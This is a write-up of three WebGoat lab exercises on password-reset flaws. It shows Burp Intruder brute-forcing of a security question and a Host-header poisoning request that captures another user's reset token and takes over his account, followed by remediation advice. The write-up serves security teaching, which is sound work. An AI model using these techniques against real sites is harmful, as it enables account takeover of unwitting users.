# Password Reset — WebGoat

**Category:** A7 Identification and Authentication Failures
**Lesson:** Password reset
**Sub-assignments covered:** Email functionality with WebWolf, Security questions, Creating the password reset link (Host header poisoning)

## Objective

Work through three distinct weaknesses in a typical "forgot password" flow: confirming the basic mail-based reset mechanism works, brute-forcing a security question that has no lockout, and — the real prize — poisoning the password reset *link* itself so a legitimate reset email sent to another user leaks their valid reset token straight to the attacker.

## Vulnerability

- **No rate-limiting on secret-question verification (CWE-307 / CWE-640):** the "Forgot your password?" flow accepts a username + a single security-question answer, with no lockout, delay, or CAPTCHA — so every combination of username and answer can simply be brute-forced.
- **Password reset poisoning via unvalidated Host header (CWE-640, chained with CWE-346 Origin Validation Error):** the server builds the *absolute URL* inside the password-reset email using the incoming request's `Host` header instead of a fixed, server-configured domain. Whoever sends the "reset my password" request controls what host that link points to — even though the request is for *someone else's* account.

---

## Part 1 — Email Functionality with WebWolf

**Goal:** just confirm the plumbing works — trigger a reset, read the resulting mail in WebWolf, and log in with the password it contains. This part isn't itself a vulnerability; it's the mechanism every later part depends on.

1. Lesson overview: log in normally first to confirm the baseline account works.

   ![Lesson overview — Account Access](../assets/a7-identification-authentication-failures/password-reset/01-lesson-overview-webwolf-email-account-access.png)

2. Used "Forgot your password?" with `pepo11@webgoat.org` (per the lesson, only the part before `@` matters — WebWolf's mailbox is keyed off the username).

   ![Forgot password form submitted](../assets/a7-identification-authentication-failures/password-reset/02-forgot-password-form-pepo11.png)

3. Opened WebWolf's **Mailbox** and read the email: a brand-new, server-generated password (`11opep`).

   ```
   Thanks for resetting your password, your new password is: 11opep
   ```

   ![WebWolf mailbox — new password emailed in plaintext](../assets/a7-identification-authentication-failures/password-reset/03-webwolf-mailbox-new-password-email.png)

4. Logged in with that password — confirms the mail round-trip through WebWolf works end to end.

   ```json
   {"lessonCompleted":true,"feedback":"Congratulations. You have successfully completed the assignment."}
   ```

   ![Logged in with the emailed password — solved](../assets/a7-identification-authentication-failures/password-reset/04-login-with-emailed-password-solved.png)

---

## Part 2 — Security Questions (No Lockout)

**Goal:** the lesson states plainly there's **no lockout mechanism** on the forgot-password page. Logged in as `webgoat` / favorite color `red`, the task is to retrieve another user's password by brute-forcing their security-question answer. Candidates given: `tom`, `admin`, `larry`.

1. Lesson overview and assignment text — explicitly calls out the missing lockout as the thing to abuse.

   ![Lesson overview — Security questions, no lockout](../assets/a7-identification-authentication-failures/password-reset/05-lesson-overview-security-questions.png)

2. Captured a baseline guess (`tom` / `red`) in Burp — rejected, response length 391 bytes:

   ```json
   {"lessonCompleted":false,"feedback":"Sorry the solution is not correct, please try again.","assignment":"QuestionsAssignment"}
   ```

   ![Burp — baseline guess rejected](../assets/a7-identification-authentication-failures/password-reset/06-burp-baseline-tom-red-rejected.png)

3. Sent the request to **Intruder** as a **Cluster bomb** attack across two payload positions: `username` and `securityQuestion`.

   - Position 1 (usernames): `tom`, `admin`, `larry`

     ![Intruder — username payload list](../assets/a7-identification-authentication-failures/password-reset/07-burp-intruder-position1-usernames.png)

   - Position 2 (favorite colors — a small, guessable answer space): `blue`, `black`, `green`, `purple`, `orange`, `yellow`

     ![Intruder — color payload list](../assets/a7-identification-authentication-failures/password-reset/08-burp-intruder-position2-colors.png)

4. 18 total combinations later, one response stood out by **length alone**: every wrong guess came back at 391 (or 402 for a couple of users with a longer feedback string) bytes, but `tom` / `purple` was the one combination worth checking closely against the others of the same user.

   ![Intruder results — one response differs in length](../assets/a7-identification-authentication-failures/password-reset/09-burp-intruder-clusterbomb-results-anomaly.png)

5. Submitted `tom` / `purple` directly on the lesson page:

   ```json
   {"lessonCompleted":true,"feedback":"Congratulations. You have successfully completed the assignment."}
   ```

   ![Security questions — tom/purple accepted](../assets/a7-identification-authentication-failures/password-reset/10-security-questions-tom-purple-solved.png)

### Why It Worked

With no rate limiting, no CAPTCHA, and no account lockout, a "security question" is only as strong as its answer space — and a favorite-color question has maybe a dozen realistic answers. A cluster-bomb attack across a handful of usernames and a handful of colors turns what's meant to be a secondary identity check into something weaker than a 2-digit PIN, fully automatable and silent (no alerts, no delays, no blocked attempts).

---

## Part 3 — Creating the Password Reset Link (Host Header Poisoning)

**Goal:** per the lesson, a reset *link* needs to be unique, single-use, and time-limited — all true here. The real assignment: reset **Tom's** password (`tom@webgoat-cloud.org`) to a password of my choosing and log in as him, **without** ever seeing his email inbox. The lesson notes ZAP won't work for this and recommends a raw HTTP tool — Burp serves the same purpose.

1. First confirmed the normal flow still works for my **own** account: "Forgot your password?" with `pepo11@webgoat.org`.

   ![Own forgot-password request sent](../assets/a7-identification-authentication-failures/password-reset/11-lesson-overview-reset-link-own-email-sent.png)

2. WebWolf's mailbox shows a proper reset **link** this time (not a plaintext password): `http://localhost:8080/WebGoat/PasswordReset/reset/reset-password/<token>`.

   ![WebWolf — password reset link email](../assets/a7-identification-authentication-failures/password-reset/12-webwolf-mailbox-reset-link-email.png)

3. Followed my own link to see the normal reset page (just confirming the expected UX before targeting Tom).

   ![Reset password page from own link](../assets/a7-identification-authentication-failures/password-reset/13-reset-password-page-own-link.png)

4. Requested a reset for **Tom's** email (`tom@webgoat-cloud.org`) through the normal UI first, to see the baseline request shape:

   ![Forgot-password request for Tom's email](../assets/a7-identification-authentication-failures/password-reset/14-forgot-password-form-tom-email-sent.png)

5. Captured that exact request in Burp — sent normally to `localhost:8080`, carrying `email=tom%40webgoat-cloud.org`:

   ```
   POST /WebGoat/PasswordReset/ForgotPassword/create-password-reset-link HTTP/1.1
   Host: localhost:8080
   ...
   email=tom%40webgoat-cloud.org
   ```

   ```json
   {"lessonCompleted":true,"feedback":"An e-mail has been send to tom@webgoat-cloud.org","assignment":"ResetLinkAssignmentForgotPassword"}
   ```

   ![Baseline request — normal Host header](../assets/a7-identification-authentication-failures/password-reset/15-burp-baseline-reset-link-request-normal-host.png)

6. Sent the **same** request again, same target, same body — but this time changed the **`Host` header** to point at WebWolf (`127.0.0.1:9090`) instead of the real app (`localhost:8080`). The server still processed it as a legitimate request for Tom's account (it's still hitting the real WebGoat backend; only the `Host` header lies about where it came from), and returned the identical success message:

   ```
   POST /WebGoat/PasswordReset/ForgotPassword/create-password-reset-link HTTP/1.1
   Host: 127.0.0.1:9090
   ...
   email=tom%40webgoat-cloud.org
   ```

   ```json
   {"lessonCompleted":true,"feedback":"An e-mail has been send to tom@webgoat-cloud.org","assignment":"ResetLinkAssignmentForgotPassword"}
   ```

   ![Same request, Host header swapped to WebWolf](../assets/a7-identification-authentication-failures/password-reset/16-burp-repeater-host-header-poisoned-webwolf.png)

7. Because the server builds the reset link's domain from whatever `Host` header the request carried, Tom's actual reset email now contains a link pointing at **WebWolf**, not WebGoat. The lesson states Tom "is quick to act" and clicks reset links immediately — so moments later, WebWolf's **Incoming requests** log shows the click land on *my* attacker-controlled server, leaking Tom's valid, still-unused reset token:

   ```
   GET /WebWolf/PasswordReset/reset/reset-password/1add02c6-89eb-4ee4-aa68-c9c9f43436a0
   ```

   ![WebWolf — Tom's reset-link click captured, leaking the token](../assets/a7-identification-authentication-failures/password-reset/17-webwolf-incoming-requests-leaked-reset-token.png)

8. The token itself is perfectly valid — only the *domain* in Tom's email was poisoned. Took that same token and pointed it at the **real** WebGoat application instead:

   ```
   http://localhost:8080/WebGoat/PasswordReset/reset/reset-password/1add02c6-89eb-4ee4-aa68-c9c9f43436a0
   ```

   ![Using the leaked token against the real WebGoat app](../assets/a7-identification-authentication-failures/password-reset/18-reset-password-page-using-leaked-token-real-webgoat.png)

9. Set a password of my choosing for Tom's account:

   ```
   Password changed successfully, please login again with your new password
   ```

   ![Password changed successfully](../assets/a7-identification-authentication-failures/password-reset/19-password-changed-successfully.png)

10. Logged in as `tom@webgoat-cloud.org` with the new password — full account takeover, without ever touching Tom's real inbox:

    ```json
    {"lessonCompleted":true,"feedback":"Congratulations. You have successfully completed the assignment."}
    ```

    ![Logged in as Tom — assignment solved](../assets/a7-identification-authentication-failures/password-reset/20-logged-in-as-tom-assignment-solved.png)

### Why It Worked

This is the classic **password reset poisoning** attack. The server trusts the client-supplied `Host` header as if it were a reliable signal of "where this app is hosted," and uses it directly to build an absolute URL that gets emailed to someone *else*. The attacker never needs access to the victim's inbox, their session, or any credential — they just need the victim to click a link that *looks* like a normal password-reset email, because it came from the real sender, about the real account, with a genuinely valid token. The only thing wrong with it is the domain, and almost nobody checks that closely before clicking "reset my password."

---

## Remediation

- **Never derive a security-sensitive URL from the `Host` header (or `X-Forwarded-Host`).** Use a fixed, server-side-configured base URL for every link sent to a user — environment-specific config, not anything read from the incoming request.
- **If multi-domain support is genuinely required**, validate the `Host` header against a strict allow-list of known-good domains before using it anywhere, and reject the request outright if it doesn't match.
- **Rate-limit and lock out password-reset / security-question attempts** — a handful of failed answers from the same account (or the same source) should trigger a cooldown, CAPTCHA, or temporary lockout, exactly like a login form would.
- **Treat security questions as a weak factor at best.** A small, predictable answer space (colors, pet names, cities) is brute-forceable in seconds; don't use them as the sole gate for anything sensitive, and never let them bypass a lockout that a direct login attempt would trigger.
- **Bind reset tokens to more than just possession of the link** — e.g. require the same session/browser that requested the reset to be the one that completes it, which would have broken this chain even with a poisoned link.
- **Short-lived, single-use tokens, invalidated immediately on first use** (the lesson calls these out as requirements) limit the damage if a token is intercepted via any mechanism, including this one.

## References

- [PortSwigger – Password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
- [OWASP – Forgot Password Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html)
- [CWE-640 – Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)
- [CWE-346 – Origin Validation Error](https://cwe.mitre.org/data/definitions/346.html)
- [OWASP – Improper Restriction of Excessive Authentication Attempts (CWE-307)](https://cwe.mitre.org/data/definitions/307.html)
